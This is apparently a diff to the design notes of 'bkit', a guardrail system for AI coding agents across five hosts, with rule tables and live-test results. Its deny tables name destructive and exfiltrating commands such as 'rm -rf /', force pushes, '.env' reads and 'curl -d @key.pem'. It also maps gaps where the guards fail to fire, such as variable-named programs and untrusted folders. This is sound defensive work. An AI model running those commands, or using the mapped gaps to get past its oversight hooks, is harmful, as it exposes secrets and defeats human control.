`SHELL_TIER_TABLE`; the only ask rows they write are the owner-answer rows (Owner answers row); the hook covers the rest (§ Permissions / auto-approve, `Shell / destructive` row) |
+| Owner answers | Shell: `bkit decisions apply --by=owner` (or `--by owner`), with the program written as `bkit`, a path, `cli.js` or a shell variable the guard cannot read (`"$B"`, `"$(which bkit)"`) | Claude Code: the hook asks on every call, in a direct chat, a workflow and a bkit-manage run. Cursor: the hook's verdict is `ask` in a direct chat and a workflow and a refusal in a bkit-manage run until a Cursor verification run passes, but Cursor runs no bkit hook today (`.cursor/hooks.json` names the unknown `sessionStop` event), so no prompt appears. Codex, OpenCode and Antigravity: allowed outside a bkit-manage run, a hard deny inside one (the owner answers from a terminal) unless the verification record below gives the host `host rule`. An owner answer chained in one command with another guarded command (a production, refused-once, secret-read or fetch hit) is a hard deny on every host; the agent runs the owner answer as a call of its own | Claude Code: hook plus generated `permissions.ask` rows, each starting with a bkit program form (`bkit`, `./*/bkit`, `/*/bkit`, a quoted `"/*/bkit"`, `node */cli.js`, `node */cli.ts`, `tsx */cli.ts`, `pnpm tsx */cli.ts`, `pnpm exec tsx */cli.ts`, `pnpm bkit`, `pnpm exec bkit`, `npx bkit`, and each after `cd * &&`) and ending in one of the four flag shapes of either spelling, so a command that only quotes the phrase (an `echo`, a commit message, a `gh` comment body) raises no prompt. OpenCode: hook plus the same globs as `"ask"` in `permission.bash`, written before the deny globs so every deny glob wins under last-match order. Codex: hook plus two flag-first `prefix_rule` entries with `decision = "prompt"` in `.codex/rules/bkit.rules`; a prefix rule matches from the first word, so a path or `"$B"` call, or a flag after other flags, gets no Codex prompt. Cursor: hook only (no project-level ask rule is confirmed for `.cursor/cli.json`). Antigravity: hook only |
+| Secret files | Read tool; shell reads on all five hosts | Read tool: deny a private-key file (Claude and OpenCode: `*.pem` / `*.p12` / `id_rsa`; Antigravity and Cursor: the key files of § Permissions / auto-approve, shell row), refuse `.env` / `.env.*` once. Read-tool `.env` exceptions: OpenCode 2.6.5's `read` tool reads it with no refusal; Grok Build reads it with no refusal (Cursor gaps above); on Antigravity CLI 1.6.1 the guardrails refusal and ReadGuard block each other's retry of `read_file .env`, and Antigravity's own `File access` prompt then appears. Shell read (`shellSecretRead` in `classifyShell`): refused once on Claude, Antigravity, Cursor (gaps above) and OpenCode, and the identical retry runs; on every host a command that prints or sends a private key's content is denied on every call (hard deny, `privateKeyContentRead`; `cat probe.pem` denied live on Codex 0.179.0); an `.env` read, and a command that names a key file through a program that does not read it (`git rm`, `git add`, `git commit -m`), are refused once on every host, Codex included, and the identical retry runs; `ls` / `stat` / `rm` / `mv` naming a key file pass | No `Bash(...)` or `permission.bash` globs on Claude or OpenCode (§ Permissions / auto-approve); parsed shell secret reads go through `bkit-guardrails` on all five hosts |
+| Network | `curl` / `wget`, fetch tool | refused once unless host in allowlist (§ Network allowlist); a call that carries a secret-named variable is a hard deny instead (Destructive commands row) | Refused once on every host (`fetch` in `classifyShell`) except Cursor (gaps above); the identical retry runs. OpenCode 2.6.5 also holds a `webfetch` to an allowlisted host once |
+| Shell-as-edit-channel | A known writer (`sed -i`, `tee`, `cp` / `mv`, `prettier --write`, … — § GateGuard), redirect into a source file; script runners stay silent; targets under the repo-root `tmp/` or in a system temp folder get nothing; any other path outside the repository keeps the advisory | Advisory: edit skips pre-edit gates | Claude, Codex and Antigravity; Antigravity holds the first call once with the advisory, and the identical retry runs. Not on Cursor (gaps above), and OpenCode 2.6.5 runs `sed -i` with no advisory |
+| GateGuard | First edit per (session, agent, file); only a file under the repo-root `tmp/` or in a system temp folder gets no checklist; any other path outside the repository keeps it, and the edit tools still refuse its first write once | Investigation checklist; gate-config path → fix-code advisory; new file → reuse nudge; `docs/**.md` → density advisory | Advisory; `BKIT_GATEGUARD=deny` denies first touch once. Gaps: none on Grok Build (gaps above); OpenCode 2.6.5 shows the new-file checklist under `tmp/` and does not hold a write outside the repo; the outside-repo hold also refuses the host's own plan files, `~/.claude/plans/*.md` on Claude Code and the `/swarm` coordinator's `plan.json` on Antigravity App |
+| ReadGuard | Repeat read of an unchanged range | Use-earlier-output note | Advisory; Antigravity delivers it by refusing the repeat read once (§ ReadGuard) |
+
+- **Fail-open at runtime, fail-closed unrendered:** a rendered hook that cannot read its payload allows the call, while unrendered guardrails templates in `.bkit/core/` check `typeof lexShell !== "function"` inside the managed block so direct execution or import fails closed instead of allowing commands. Cursor's `failClosed` on `bkit-guardrails.cjs` blocks when the hook process exits non-zero, once Cursor loads `.cursor/hooks.json`.
 - **Tool allowlists:** per-agent `tools:` gives reviewers read tools only. Codex ignores `tools:` (§ Codex CLI).
 
 **Live checks (a scratch consumer installed with all five hosts; the probe asks the agent to run a main-checkout `git switch -c` and to repeat it if refused):**
@@ -330,11 +335,12 @@ Per-action gates on all five hosts, subagents included, enforced by each host's
 <!-- prettier-ignore -->
 | Host | Refused once, then the retry | Production ask | User-level permission file |
 | --- | --- | --- | --- |
-| Claude Code 2.1.317 | Proven in headless mode with `--permission-mode acceptEdits` and with `--permission-mode auto`, and from a subagent started through the `Agent` tool: the first call is refused with the reason, the identical retry runs, and no prompt appears. Headless mode shows no prompt, so a desktop `auto` session is not proven. An untrusted workspace ignores the `permissions.allow` rules of `.claude/settings.json`, so the retry also needs an allow rule for the command (an `--allowedTools` flag or a trusted workspace); without one the permission system itself blocks the retry with "This command requires approval" | Headless mode returns the guard's production refusal for `git push origin main`; the native ask prompt is not seen | `~/.claude/settings.json` |
-| Codex 0.166.0 | Not proven: the scratch `.codex/` layer is untrusted, so the hook never fired and the command ran on the first call. Persisted hook trust or `--dangerously-bypass-hook-trust` is needed, and the check does not use the bypass. Trusting the scratch folder per run with `-c 'projects."<scratch>".trust_level="trusted"'` fails: Codex prints "Codex is ignoring 1 unrecognized configuration setting ... `projects."<scratch>"` is ignored" and the command still runs on the first call | Not proven | `~/.codex/config.toml` |
-| Cursor (`cursor-agent`) | Not proven: `Authentication required. Please run 'agent login' first, or set CURSOR_API_KEY environment variable.` | Not proven | `~/.cursor/cli-config.json` (keys `permissions.allow`, `permissions.deny`, `approvalMode`) |
-| OpenCode 2.1.4 | Proven with `opencode run --standalone --auto -m opencode/big-pickle` started in the scratch consumer with the process directory and `$PWD` both set to it: the first call is refused with the reason and the identical retry runs. OpenCode loads the plugins of every `.opencode/plugin/` folder from the project up through its parent directories and keeps only the first plugin per `id`, so a consumer nested inside another checkout that holds an older `bkit-guardrails.js` runs that older copy (no refusal) until the copies share one bkit version. OpenCode takes its working directory from `$PWD`, not the process directory | Proven with the same `opencode run` command in the scratch consumer (process directory and `$PWD` both set to it, probe prompt passed from a file) for `gh pr merge 12 --squash`: OpenCode shows no prompt, and the first call fails with `Blocked by bkit OpenCode guardrails: gh pr merge. NEVER run a production command from a workflow, a bkit-manage run or a host that cannot prompt. Run it from a direct Claude Code or Cursor chat. Rule gh-pr-merge: repeating the call does not run it.` | `~/.config/opencode/opencode.jsonc` (a `.jsonc` file; no separate global permission-mode preset outside its permission rules) |
-| Antigravity (`agy` 1.5.19) | Not proven: `RESOURCE_EXHAUSTED (code 429): Individual quota reached` | Not proven; Antigravity stays out of `PROMPTING_HOSTS` | `~/.gemini/config/config.json`, key `userSettings.permissionPreset` (value `AGENT_PERMISSION_PRESET_TURBO` on the checked machine) |
+| Claude Code 2.1.353 | Proven in `acceptEdits`, `auto` and `bypassPermissions`, and in a subagent, which keeps its own hold: `git branch -D`, `git switch` and a feature push are refused once with the reason, and the identical retry runs. An untrusted workspace ignores the `permissions.allow` rules of `.claude/settings.json`, so the retry also needs an allow rule for the command (an `--allowedTools` flag or a trusted workspace); without one the permission system itself blocks the retry with "This command requires approval" | Proven: `git push origin main` and `gh pr merge` show Claude's own approval prompt, raised by the hook's `ask`, in `acceptEdits`, `auto` and `bypassPermissions` | `~/.claude/settings.json` |
+| Codex CLI 0.179.0 | Proven once the `.codex/` layer is trusted (§ Codex CLI): `git branch -D`, `git switch`, a feature push and an off-list `curl` are refused once and the identical retry runs. Before both steps the hook never fires and the command runs on the first call; per-run trust with `-c 'projects."<scratch>".trust_level="trusted"'` is ignored. A `spawn_agent` subagent shares its parent's session id, so it consumes a hold the parent's call set | None: Codex hooks cannot prompt, so `git push origin main` is a hard deny | `~/.codex/config.toml` |
+| Cursor IDE 3.35.11 | Not with the shipped `.cursor/hooks.json`, which Cursor rejects (gaps above). With `sessionStop` renamed to `sessionEnd`, all 7 hooks load: `cat .env` is refused once, and `--no-verify`, a force push and `bkit manage end` are hard-denied | With the `sessionEnd` rename: `git push origin main` shows the hook's approval card, also under Run Mode `Run Everything (Unsandboxed)` | none: Run Mode and MCP enablement live in Cursor's app state; the IDE ignores `.cursor/cli.json` |
+| Grok Build 2.0.25 (Cursor CLI) | Not proven: no bkit hook sees a `Shell` call (gaps above). The `deny` rows of `.cursor/cli.json` and `.claude/settings.json` hold, and the default Auto-review classifier rejects a force push, `--no-verify` and `git stash drop` as retryable, not as policy denies | Not proven | `~/.grok/config.toml` (`[permission]`, `[features] cursor_hook_entries`); `~/.cursor/cli-config.json` is ignored |
+| OpenCode 2.6.5 | Proven with the shipped config, without `--auto`: `git switch`, a feature push, `git branch -D` and an off-list `curl` are refused once and the identical retry runs. OpenCode loads the plugins of every `.opencode/plugin/` folder from the project up through its parent directories and keeps only the first plugin per `id`, so a consumer nested inside another checkout that holds an older `bkit-guardrails.js` runs that older copy (no refusal) until the copies share one bkit version. OpenCode takes its working directory from `$PWD`, not the process directory | None: `git push origin main` and `gh pr merge` are hard-denied with no prompt | `~/.config/opencode/opencode.jsonc` (a `.jsonc` file; no separate global permission-mode preset outside its permission rules). OpenCode Desktop keeps `Auto-accept permissions` in app state |
+| Antigravity CLI 1.6.1 and App 2.41.3 | Proven under CLI `--mode auto` and App `Auto` and `Turbo`: `git push`, `git switch`, `git branch -D`, an off-list `curl`, `cat .env` and `sed -i` are refused once and the identical retry runs, and an `invoke_subagent` child keeps its own hold. `/swarm` workers run no bkit hook (§ Antigravity) | None: `git push origin main` is a hard deny; Antigravity stays out of `PROMPTING_HOSTS` | CLI: `~/.gemini/antigravity-cli/settings.json`. App: `~/.gemini/config/config.json`, keys `userSettings.permissionPreset` and `userSettings.autoExecutionPolicy` (§ Smooth managed runs), plus per-project grants in `~/.gemini/config/projects/<uuid>.json` |
 
 **Owner-answer verification record (managed-run settings from § Smooth managed runs):** a host leaves `bkit decisions apply --by=owner` to its own permission row in a bkit-manage run (verdict `host rule`) only when every listed setting prompted or refused the call. A host that ran the call silently under any setting, or could not be run, keeps the guard's refusal, so a bkit-manage run there is answered from a terminal. Codex and OpenCode were checked in a scratch consumer outside the repo, installed with the generated rows, against a throwaway decision file.
 
@@ -343,11 +349,11 @@ Per-action gates on all five hosts, subagents included, enforced by each host's
 | --- | --- | --- | --- |
 | Claude Code | Claude desktop in `auto`, `Accept edits` and `Bypass permissions`, manager chat and a worker chat after a relayed answer (14 and 18 December 2026); a worker chat over Remote Control from the phone is not yet run | `prompted` | `ask` |
 | Codex 0.179.0 | Not run: `codex exec` in the scratch consumer reports that untrusted project-local configuration is disabled, so `.codex/rules/bkit.rules` and the hooks do not load; trusting the folder (`codex exec --trust`) writes the owner's user-level `~/.codex/config.toml`, which the check does not change. The generated rules parse in `codex execpolicy check`, which returns the prompt decision for `bkit decisions apply --by=owner` and `--by owner` | `not run` | `refuse` |
-| Cursor | Not run: no Cursor CLI was available on the checked machine; the hook prompts in every mode | `not run` | `ask` |
+| Cursor | Field tests (IDE 3.35.11 and CLI): the IDE ran every owner-answer form, the `"$B"` form included, with no prompt; the CLI in a Cursor-only repo ignores the ask rows of `.cursor/cli.json` (its `deny` rows load) and ran the command with no prompt; the CLI prompted in every mode only through its Claude-compat layer, when `.claude/settings*.json` was present; Cursor runs no bkit hook today because `.cursor/hooks.json` names the unknown `sessionStop` event | `ran silently` | `refuse` |
 | OpenCode 2.1.4 | `opencode run --standalone --auto -m opencode/big-pickle` with the generated `permission.bash` ask globs: the call ran twice with no prompt and no refusal (the throwaway file then stopped it for its own reason) | `ran silently` | `refuse` |
 | Antigravity | Not run: the host has no prompt for a hook to use | `not run` | `refuse` |
 
-**`"$B"` and path forms of an owner answer:** the guard reads a program word it cannot resolve (`"$B"`, `"${BKIT}"`, `"$(which bkit)"`) as bkit, so every host's hook gives the variable form the same verdict as `bkit decisions apply --by=owner`. The Claude Code ask rows and the OpenCode ask globs start with `*`, so they match it too. A Codex `prefix_rule` matches from the first word, so on Codex the variable or path form gets no prompt from the rule; outside a managed run the call runs there.
+**`"$B"` and path forms of an owner answer:** the guard reads a program word it cannot resolve (`"$B"`, `"${BKIT}"`, `"$(which bkit)"`) as bkit, so every host's hook gives the variable form the same verdict as `bkit decisions apply --by=owner`. The Claude Code ask rows and the OpenCode ask globs start with a bkit program form, so they leave the `"$B"` form to the hook: Claude Code asks through the hook (Cursor's hook verdict is also `ask`, but Cursor runs no bkit hook today, so no prompt appears). On OpenCode and Codex the `"$B"` form runs with no prompt in a plain chat or a workflow, and a bkit-manage run refuses it. A Codex `prefix_rule` matches from the first word, so on Codex the variable or path form gets no prompt from the rule.
 
 ---
 
@@ -356,7 +362,7 @@ Per-action gates on all five hosts, subagents included, enforced by each host's
 <!-- prettier-ignore -->
 | Concern | Claude | Cursor |
 | --- | --- | --- |
-| Config file | `.claude/settings.json` → `hooks.SessionStart[].hooks[].command` | `.cursor/hooks.json` → `hooks.sessionStart[].command` (separate JSON file) |
+| Config file | `.claude/settings.json` → `hooks.SessionStart[].hooks[].command` | `.cursor/hooks.json` → `hooks.sessionStart[].command` (separate JSON file). Cursor rejects the whole file when one event name is unknown, as the shipped `sessionStop` is (§ Guardrails) |
 | Script location | `.claude/hooks/*.sh` | `.cursor/hooks/*.sh` |
 | Trigger names | `SessionStart`, `Stop`, others | `sessionStart`, `stop` (camelCase, lowercase first letter) |
 | Stdin payload | `{ session_id, transcript_path, cwd, permission_mode }` | `{ session_id, is_background_agent, composer_mode }` (sessionStart); `{ status }` (stop) |
@@ -413,7 +419,7 @@ Per host, outside the parts:
   - The Claude hook prints `permissionDecision: "deny"` with a `permissionDecisionReason` for a hard deny and a first refused-once call, and `permissionDecision: "ask"` only for the production tier in a direct chat and for `bkit decisions apply --by=owner` in every mode, then exits 0, so stdout JSON is the active gate.
   - The OpenCode plugin throws every time on `deny` and production, holds once per `(sessionID, workdir, command)` on refuse-once and `secret` commands while allowing the identical retry, omits GateGuard checklists and `KNOWN_WRITERS`, and fails open on malformed payloads.
 - Verified live on OpenCode 2.1.4 (`opencode debug config` and `opencode --standalone --auto --prompt` against a local mock OpenAI-compatible server in an isolated scratch directory):
-  - OpenCode 2.1.4 loads `permission.bash` with no deprecation warning and normalises each entry into `{ action: "shell", resource, effect }` in its merged `permissions` array; under `--auto`, `"ask"` entries are auto-approved while `"deny"` entries still block.
+  - OpenCode 2.1.4 loads `permission.bash` with no deprecation warning and normalises each entry into `{ action: "shell", resource, effect }` in its merged `permissions` array; under `--auto`, `"ask"` entries are auto-approved while `"deny"` entries still block. OpenCode 2.6.5 does the same under `--auto` and under OpenCode Desktop's `Auto-accept permissions` (off by default).
   - At runtime, OpenCode 2.1.4 invokes the terminal tool as `shell` (and `bash` on v1 / title-generation paths); throwing `BkitGuardrailsDeny` in `execute.before` aborts execution before the command runs and returns the refusal message to the model in the tool error payload, even under `--auto`.
 - Read from vendor documentation only:
   - Claude Code blocks or prompts a tool call on a `PreToolUse` hook's `permissionDecision: "deny"` or `"ask"`. Whether those hook decisions outrank `permissions.allow` (`Bash(*)`) in a live Claude Code session is not checked.
@@ -435,8 +441,8 @@ The session-start nudge, on all five hosts (Claude, Codex, Antigravity, Cursor,
 
 - Claude: `SessionStart` fires again with `source: "compact"`. The hook sends `BKIT_RULES_COMPACT_ADVISORY` in place of the startup sentence: the earlier read is gone, read the file again before the next action. Every other `source` gets the startup sentence.
 - Codex: `SessionStart` fires with `source: "compact"`. `bkit-rules.cjs` emits `RULES_COMPACT_ADVISORY` under `hookEventName: "SessionStart"` and marks the session advised so `PreToolUse` stays silent.
-- OpenCode: 1.x fires the `event` hook with `event.type === "session.compacted"` in `server()`, and 2.x fires `ctx.event.subscribe("session.compaction.ended", …)` in `setup(ctx)`. Either event re-arms the session so the next deliverable tool result appends `RULES_COMPACT_ADVISORY` once; an undeliverable call leaves the re-armed nudge unspent for the next valid call.
-- Cursor, Antigravity: neither host exposes a verified native post-compaction context-injection route. Cursor `preCompact` fires before the summary and `sessionStart` is not verified to re-fire after compaction, and Antigravity exposes no compaction hook (§ ReadGuard).
+- OpenCode: 1.x fires the `event` hook with `event.type === "session.compacted"` in `server()`, and 2.x fires `ctx.event.subscribe("session.compaction.ended", …)` in `setup(ctx)`. Either event re-arms the session so the next deliverable tool result appends `RULES_COMPACT_ADVISORY` once; an undeliverable call leaves the re-armed nudge unspent for the next valid call. On OpenCode 2.6.5 no advisory follows `/compact`.
+- Cursor, Antigravity: neither host exposes a verified native post-compaction context-injection route. Cursor `preCompact` fires before the summary and `sessionStart` is not verified to re-fire after compaction, and Antigravity exposes no compaction hook (§ ReadGuard). No advisory follows `/compact` or a resumed session on Grok Build 2.0.25 (`agent -c`), Antigravity CLI 1.6.1 (`--continue`) or Antigravity App 2.41.3.
 
 **Codex registration:** `SessionStart` plus two single-value `PreToolUse` groups (`apply_patch`, `Bash`), the shape every shipped Codex matcher uses. Alternation is unverified on that host, where a matcher that never fires still installs and exits 0 silently. Project-local hooks load only once the `.codex/` layer is trusted (§ Supported hosts).
 
@@ -470,7 +476,7 @@ It is fail-open and includes subagents. It dedups on `(session, agent, file)` vi
 | Claude | `bkit-gateguard.cjs` (CJS) | `.claude/hooks/bkit-gateguard.cjs` | `.claude/settings.json` → `hooks.PreToolUse` on `Edit\|Write\|MultiEdit\|NotebookEdit` (`notebook_path`) |
 | Codex | `bkit-gateguard.cjs` (CJS) — Claude's stdin / stdout contract; parses the `apply_patch` envelope for target paths | `.codex/hooks/bkit-gateguard.cjs` | `.codex/hooks.json` → `hooks.PreToolUse` on `apply_patch` |
 | Antigravity | `bkit-gateguard.cjs` (CJS) — Antigravity's `{ toolCall, conversationId }` stdin / `{ decision, reason }` stdout; IDE `write_to_file` / `replace_file_content` / `multi_replace_file_content` (`args.TargetFile`) and App 2.0 `write_file` / `edit_file` (`args.Path`) | `.agents/plugins/bkit/hooks/bkit-gateguard.cjs` | `.agents/plugins/bkit/hooks.json` → `hooks.PreToolUse` on `write_to_file\|replace_file_content\|multi_replace_file_content\|write_file\|edit_file` |
-| Cursor | `bkit-gateguard.cjs` (CJS) — managed block generated from the same parts as the Claude twin, so byte-identical | `.cursor/hooks/bkit-gateguard.cjs` | `.cursor/hooks.json` → `preToolUse` (matcher `Write\|Delete`), no `failClosed`, because an advisory hook that fails closed would block the edit it only meant to comment on |
+| Cursor | `bkit-gateguard.cjs` (CJS) — managed block generated from the same parts as the Claude twin, so byte-identical | `.cursor/hooks/bkit-gateguard.cjs` | `.cursor/hooks.json` → `preToolUse` (matcher `Write\|Delete`), no `failClosed`, because an advisory hook that fails closed would block the edit it only meant to comment on. Grok Build 2.0.25 refuses to load this entry and the `Read\|TabRead` one below ("its matcher never takes Shell"), even with `cursor_hook_entries` on and `sessionEnd` in place |
 | Cursor | `bkit-guardrails.cjs` (CJS) — the destructive-op / secret-exposure gates shared by all five hosts' hooks (`classifyShell`), paired with the host deny lists bkit generates on Claude, OpenCode, Codex and Cursor | `.cursor/hooks/bkit-guardrails.cjs` | `.cursor/hooks.json` → `beforeShellExecution` + `preToolUse` (`Read\|TabRead`), both `failClosed` |
 | OpenCode | `bkit-gateguard.js` (ESM) | `.opencode/plugin/bkit-gateguard.js` | `.opencode/opencode.json` → `plugin` array, spec `./plugin/bkit-gateguard.js` (config-file-relative; OpenCode 2.0 reads a bare `.opencode/…` spec as an npm package and fails to load — the plugin also auto-loads from `.opencode/plugin/`) |
 
@@ -495,6 +501,7 @@ Uninstall strips the block and leaves the consumer's driver working. `bkit-guard
 - Antigravity: each `invoke_subagent` child runs in its own fresh conversation (`conversationId`), so it gets its own checklist.
 - Cursor: no subagent marker.
 - OpenCode: a subagent runs in its own session.
+- Antigravity App `/swarm` workers run no bkit hook at all (§ Antigravity).
 
 On Codex and Cursor a subagent editing a file its parent already touched gets no checklist.
 
@@ -517,10 +524,10 @@ Tool registration, target extraction and delivery are three separate checks. A f
 | Host | Edit tools covered | Shell covered | Delivery boundary |
 | --- | --- | --- | --- |
 | Claude | `Edit`, `Write`, `MultiEdit`, `NotebookEdit` | `Bash` | `PreToolUse.additionalContext` is emitted before the tool runs, but the model reads it on its next request beside the tool result. The reminder may reach the model only after the pending edit ran. |
-| Cursor | `Write`, `Delete` | `beforeShellExecution` guard | The shipped edit driver sends `additional_context` on an allow. Current docs describe `agent_message` for a denied call, so the `additional_context` envelope is unverified. Shell hooks document `agent_message` separately. |
+| Cursor | `Write`, `Delete` | `beforeShellExecution` guard | None of it runs while Cursor rejects `.cursor/hooks.json` (§ Guardrails). The shipped edit driver sends `additional_context` on an allow. Current docs describe `agent_message` for a denied call, so the `additional_context` envelope is unverified. Shell hooks document `agent_message` separately. |
 | Codex | `apply_patch` (every target in the batch) | `Bash` initial commands | `PreToolUse.additionalContext` is documented as model-visible. Timing before the pending edit is unverified. Later interactive input through `write_stdin` is not checked. The `.codex/` layer must be trusted. |
 | Antigravity | `write_to_file`, `replace_file_content`, `multi_replace_file_content`, `write_file`, `edit_file` | `run_command` | Deny once with the reminder as `reason`, then allow the identical retry. No new shell denial. |
-| OpenCode | `write`, `edit`, `patch` | `shell` / `bash` | Edit tools: the advisory is appended to the tool result after the edit. This is an explicit gap: it is not before-edit coverage. Shell: `bkit-guardrails.js` holds the first call once with the reminder as the thrown reason, then allows the identical retry. |
+| OpenCode | `write`, `edit`, `patch` | `shell` / `bash` | Edit tools: the advisory is appended to the tool result after the edit. This is an explicit gap: it is not before-edit coverage. Shell: `bkit-guardrails.js` holds the first call once with the reminder as the thrown reason, then allows the identical retry; on OpenCode 2.6.5 `sed -i` runs with no hold. |
 
 Arbitrary custom or MCP tools are not inferred from a generic tool name.
 
@@ -576,6 +583,7 @@ It is fail-open and never blocks. The log lives in per-user OS temp (`bkit-readg
 **Gaps:**
 
 - Codex has no read tool, so it tracks shell reads only.
+- Cursor runs `.cursor/hooks/bkit-readguard.cjs` only once `.cursor/hooks.json` loads, and on Grok Build only with `cursor_hook_entries` on (§ Guardrails). In a repo that also installs Claude, Cursor shows the note from the `.claude/settings.json` hook instead.
 - Codex and Cursor tool payloads carry no subagent id, and Codex subagents share the parent `session_id`, so a subagent can be told about its parent's read. The note's re-read clause covers it. On Antigravity each `invoke_subagent` call gets its own `conversationId`.
 - Antigravity and OpenCode 2.0 never reset on a summary. The same clause covers it.
 - OpenCode's note arrives with the repeated read, not before it. Antigravity's note costs one extra call (the retry).
@@ -589,12 +597,12 @@ It is fail-open and never blocks. The log lives in per-user OS temp (`bkit-readg
 <!-- prettier-ignore -->
 | Concern | Claude | Codex | Antigravity | Cursor | OpenCode |
 | --- | --- | --- | --- | --- | --- |
-| File / secrets — read tool | `.claude/settings.json` → `permissions` `Read(...)`: `*.pem` / `*.p12` / `id_rsa` deny; no ask rule: `.claude/hooks/bkit-guardrails.cjs` refuses a `.env` / `.env.*` read once and runs the identical retry (`.env.example` allowed) | none — no file-read tool | `.agents/plugins/bkit/hooks/bkit-guardrails.cjs` via `PreToolUse` (`view_file` `AbsolutePath`, `read_file` `Path`) — key deny; `.env` / `.env.*` refused once; `.env.example` allowed | `.cursor/hooks/bkit-guardrails.cjs` via `preToolUse` (`Read\|TabRead`) — key deny; `.env` / `.env.*` refused once; `.env.example` allowed | `.opencode/opencode.json` → `permission.read` map — key deny, no ask rule; `.opencode/plugin/bkit-guardrails.js` refuses `.env` / `.env.*` once; `.env.example` allowed |
-| File / secrets — shell (`cat .bkit/.env`) | `.claude/hooks/bkit-guardrails.cjs` via `PreToolUse` (`Bash`) evaluates `shellSecretRead` (`classifyShell`) on the parsed command, refuses the first call with `permissionDecision: "deny"` and runs the identical retry; a command that exposes a private key's content (the Codex column's rule) is denied on every call. `.claude/settings.json` carries no `Bash(...)` secret-read globs, because a command-text glob cannot tell `cat .env` from `cp .env.example .env`, a grep pattern or a commit message, and a static ask stalls autonomous and cloud runs. A file command Claude recognises (`cat`, `head`, `tail`, `sed`, `tee`) on a key file inside the project also hits the `Read(...)` deny | same detection as Cursor via `PreToolUse` (`Bash`), plus a deny on every call for a command that exposes a private key's content (not verified on a real Codex host). Key files: `id_rsa`, `id_dsa`, `id_ecdsa`, `id_ed25519` (not `*.pub`), `*.pem`, `*.p12`, `*.pfx`, `*.key`, and a glob that can match one of those names (`~/.ssh/*`, `~/.ssh/id_*`, `*.pem`; not `~/.ssh/*.pub` or a bare `*`). Exposing is printing: a file operand of a program that prints it (`cat`, `head`, `base64`, the file after a `grep` / `sed` / `awk` pattern unless an option supplies the pattern, skipping option values such as `grep -A 2`), a `<` input file, `dd if=`, `git show` / `git cat-file` of `rev:path`, `git diff --no-index`, the `-in` file of `openssl base64` / `enc` / `asn1parse`, or the input of `openssl rsa` / `pkey` / `ec` / `dsa` / `pkcs8` / `pkcs12` / `storeutl` unless `-pubout`, `-noout` or `pkcs12 -nokeys` leaves the key out and no `-text` puts it back. Exposing is also sending: an `@file` word (`curl -d @key.pem`, `-F f=@key.pem`), `curl -T` / `wget --post-file`, or an `scp` / `rsync` source copied to `host:`. All of it is found through wrappers and `sh -c` scripts. A key a program only uses (`ssh -i`, `curl --cacert`, `openssl x509 -in`), writes (`-out`, `-keyout`, `ssh-keygen -f`), edits in place (`sed -i`) or names (`git rm`, `git add`, `git commit -m`) is refused once, while `ls` / `stat` / `rm` / `mv` naming it pass as in the Cursor column. The rule goes by file name: a key copied or linked to another name, a path in a variable, `xargs`, `find -exec`, `source` and script languages are not caught. Every other secret read, `.env` / `.env.*` included, is refused once and the identical retry runs | same detection as Cursor via `PreToolUse` (`run_command`) — refused once, the identical retry passes; a command that exposes a private key's content (the Codex column's rule) is denied on every call | `beforeShellExecution` refuses once any program naming `.env`, `.env.*` (not `.env.example`) or a key file of the Codex column, globs included (args, option values, `< file`, `--opt=file`, `@file`, `rev:file`, copy sources, `sh -c` scripts); redirect targets, copy destinations, grep / rg / `git grep` patterns (past option values such as `grep -A 2`), `jq` / `yq` filters, inline code (`node -e` / `-p`, `python -c`, the `sh -c` script itself, whose commands are checked on their own), comments and `ls` / `stat` / `test` / `touch` / `rm` / `mv` / `ln` / `chmod` / `echo` pass; a command that exposes a private key's content (the Codex column's rule) is denied on every call | `.opencode/plugin/bkit-guardrails.js` evaluates `shellSecretRead` (`classifyShell`) on the parsed command and holds once per `(sessionID, workdir, command)`, allowing the identical retry; a command that exposes a private key's content (the Codex column's rule) is denied on every call; `.opencode/opencode.json` carries no `permission.bash` secret-read globs for the same reason as Claude |
-| Shell / destructive | `.claude/hooks/bkit-guardrails.cjs` via `PreToolUse` (`Bash`) evaluates the tiers on the parsed command via `classifyShell` (`permissionDecision: "deny"` for a hard deny and a first refused-once call; `"ask"` only for the production tier in a direct chat and for `bkit decisions apply --by=owner` in every mode), catching wrapped commands (`env -u FOO …`) and multi-flag clusters (`-uvf`). Host deny: `bkit install` and `bkit upgrade` generate `Bash(...)` `permissions.deny` globs (hard tier only) and the eight owner-answer `permissions.ask` rows (§ Guardrails, Owner answers row) in `.claude/settings.json` from `SHELL_DENY_TABLE` and the always-denied stash row of `SHELL_TIER_TABLE` (`.bkit/core/engine/install/shell-permissions.ts`, leaving zero `Bash(...)` rows in `.bkit/shared/.claude/settings.json`). Claude Code loads them in every folder, an untrusted one too, so they refuse the command even when the hook is missing or has crashed: force-push in any argument position (`--force`, `--force-with-lease`, `--force-if-includes`, `-f` / `-{u,v,q,n,d,4,6}f*`, `+refspec`, global `-*` options), `--no-verify` and `git commit -n`, `sudo`, `doas`, package publish, `gh repo delete`, `pnpm bkit:text:ceiling update`, `bkit manage end`, `rm -rf` / `rm -fr` on bare `/`, `~`, `~/`, `$HOME`, `$HOME/`, `${HOME}` and `${HOME}/`, `chmod -R 777 /`, and `git stash drop` / `clear`. Left to the hook: a `HUSKY=0` prefix and `core.hooksPath`, a flag before `publish` (`pnpm -r publish`), `node …/cli.js manage end`, the `/*` root forms (Claude reads `*` as any text, so a `/*` row would also refuse `rm -rf /tmp/x`), and every other row. Shell `curl` / `wget` carry no `Bash(...)` ask row — `permissions` cannot match a URL host, so only `WebFetch` is domain-allowlisted | `.codex/hooks/bkit-guardrails.cjs` via `PreToolUse` (`Bash`) — Cursor's parsed tiers; hard deny blocks; refused once (the first call is denied with the advice, the identical retry in the same cwd runs); production is denied every time, because Codex cannot prompt. Host deny: `.codex/rules/bkit.rules` holds the same hard-deny rows as `prefix_rule(..., decision = "forbidden")`, loaded only once the project `.codex/` layer is trusted, the same as the hooks. It matches an argument prefix, so the hook keeps a force or `--no-verify` flag after the first argument, a `-n` followed by more than one further letter in the same token (`git commit -nam` is listed; longer `-n` clusters are not), `git -C <path>` (`git -C <path> stash drop` too), `+refspec`, `--force-with-lease=<ref>`, `HUSKY=0` and `core.hooksPath`, a flag before `publish`, `node …/cli.js manage end`, likely the `$HOME` root forms inside a `bash -lc` script, and every other row | same hook via `PreToolUse` (`run_command`) — Cursor's parsed tiers; hard deny blocks every time; refused once; production is denied every time (Antigravity stays out of `PROMPTING_HOSTS`, § Guardrails live checks). Host deny: none, because Antigravity keeps its permission rules in user settings or the app's UI, so every row is left to the hook | `.cursor/hooks/bkit-guardrails.cjs` via `beforeShellExecution` — same tiers, classified on the parsed command: git subcommand after global options (`-C`, `-c`, `--git-dir`, …), flags in any order, short clusters 